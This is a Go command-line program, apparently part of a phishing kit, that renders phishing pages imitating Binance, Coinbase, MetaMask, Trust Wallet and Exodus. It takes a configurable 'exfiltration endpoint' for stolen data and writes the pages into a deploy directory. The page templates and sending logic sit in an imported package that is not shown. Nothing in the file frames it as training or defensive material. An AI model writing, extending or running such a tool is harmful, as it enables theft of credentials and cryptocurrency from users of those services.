package main

import (
	"flag"
	"fmt"
	"os"
	"path/filepath"

	"wuzengo/internal/phishing"
)

func main() {
	var (
		target        = flag.String("target", "", "Target template name (binance, coinbase, metamask, trustwallet, exodus)")
		outputDir     = flag.String("output", "./deploy/phish", "Output directory for generated HTML files")
		brandName     = flag.String("brand", "", "Brand name (defaults to target name)")
		brandLogo     = flag.String("logo", "", "Brand logo URL (optional)")
		exfilEndpoint = flag.String("exfil", "/api/v1/phish/exfil", "Exfiltration endpoint URL")
		listTargets   = flag.Bool("list", false, "List available templates and exit")
	)

	flag.Parse()

	if *listTargets {
		names, err := phishing.TemplateNames()
		if err != nil {
			fmt.Fprintf(os.Stderr, "Error listing templates: %v\n", err)
			os.Exit(1)
		}
		fmt.Println("Available phishing templates:")
		for _, name := range names {
			fmt.Printf("  - %s\n", name)
		}
		os.Exit(0)
	}

	if *target == "" {
		fmt.Fprintln(os.Stderr, "Error: --target is required")
		flag.Usage()
		os.Exit(1)
	}

	// Validate target exists
	tmpl, err := phishing.GetTemplate(*target)
	if err != nil {
		fmt.Fprintf(os.Stderr, "Error: template %q not found: %v\n", *target, err)
		os.Exit(1)
	}
	_ = tmpl // suppress unused warning

	// Set default brand name if not provided
	if *brandName == "" {
		*brandName = *target
	}

	data := phishing.PhishData{
		Target:        *target,
		BrandName:     *brandName,
		BrandLogo:     *brandLogo,
		ExfilEndpoint: *exfilEndpoint,
	}

	html, err := phishing.RenderPhishPage(*target, data)
	if err != nil {
		fmt.Fprintf(os.Stderr, "Error rendering template: %v\n", err)
		os.Exit(1)
	}

	// Ensure output directory exists
	if err := os.MkdirAll(*outputDir, 0o755); err != nil {
		fmt.Fprintf(os.Stderr, "Error creating output directory: %v\n", err)
		os.Exit(1)
	}

	// Write HTML file
	outputFile := filepath.Join(*outputDir, *target+".html")
	if err := os.WriteFile(outputFile, []byte(html), 0o644); err != nil {
		fmt.Fprintf(os.Stderr, "Error writing output file: %v\n", err)
		os.Exit(1)
	}

	fmt.Printf("Generated phishing page: %s\n", outputFile)
}

// Version is set by goreleaser
var Version = "dev"

// Commit is set by goreleaser
var Commit = "none"
